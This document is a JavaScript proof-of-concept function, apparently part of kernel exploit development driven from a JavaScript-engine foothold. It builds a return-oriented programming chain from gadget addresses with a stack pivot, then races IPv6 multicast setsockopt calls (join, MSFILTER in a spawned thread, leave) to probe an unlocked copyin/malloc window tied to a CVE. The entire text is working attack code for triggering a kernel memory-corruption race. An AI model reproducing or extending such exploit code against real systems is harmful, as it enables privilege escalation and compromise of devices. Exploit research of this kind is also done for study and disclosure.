// CVE control: loop MSFILTER with nsrcs=0 (skips the INP_WUNLOCK block),
// then leave. If this survives while probe29 (nsrcs=1 + leave) dies, the
// unlocked copyin/malloc window is the trigger.
function poc_run(){
  const b=Number(native_context.targets.errno_fn)-OFFSETS.lk_errno,t=native_context.targets,w=(a,v)=>write64(a,v);
  const m=(n)=>{const p=malloc(n);for(let i=0;i<n;i++)write8(p+i,0);return p;};
  const rq=m(20);w(rq,0x2ff);w(rq+12,0xadde0000);w(rq+16,1);
  const mf=m(0x98);w(mf,1);w(mf+4,1);w(mf+8,0);w(mf+0x10,0x1c1c);w(mf+0x18,0x2ff);w(mf+0x24,0xadde0000);
  const st=m(0x800),ct=m(8),pt=m(8),tl=m(0x40),ts=m(0x10);
  w(ts,0);w(ts+8,50000000);
  const H=st+0x400;let i=0;const e=(x)=>{w(H+i*8,x);i++;};const pr=(g,x)=>{e(g);e(x);};
  pr(t.pop_rax,0x69);pr(t.pop_rdi,5);pr(t.pop_rsi,41);pr(t.pop_rdx,74);pr(t.pop_rcx,mf);pr(t.pop_r8,0x98);pr(t.pop_r9,0);
  e(t.syscall_wrapper);e(t.pop_rsp);e(H);
  const p=m(0x68);w(p,t.pop_rax);w(p+0x10,st);w(p+0x18,0x400);w(p+0x20,tl);w(p+0x30,ct);w(p+0x38,pt);
  globalThis.PROBE_OUTPUTS=[{tag:'ctid',addr:ct,length:8},{tag:'ptid',addr:pt,length:8},{tag:'rq',addr:rq,length:20}];
  return [
    {rax:SYSCALL.socket,address:t.syscall_wrapper,args:[28,2,0,0,0,0],tag:'sk'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[5,41,12,rq,20,0],tag:'join'},
    {address:b+0x1d470,args:[p,0x68],tag:'thr'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'s50'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[5,41,13,rq,20,0],tag:'leave'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'sp'},
    {address:native_context.targets.errno_fn,args:[],tag:'errno'}
  ];
}
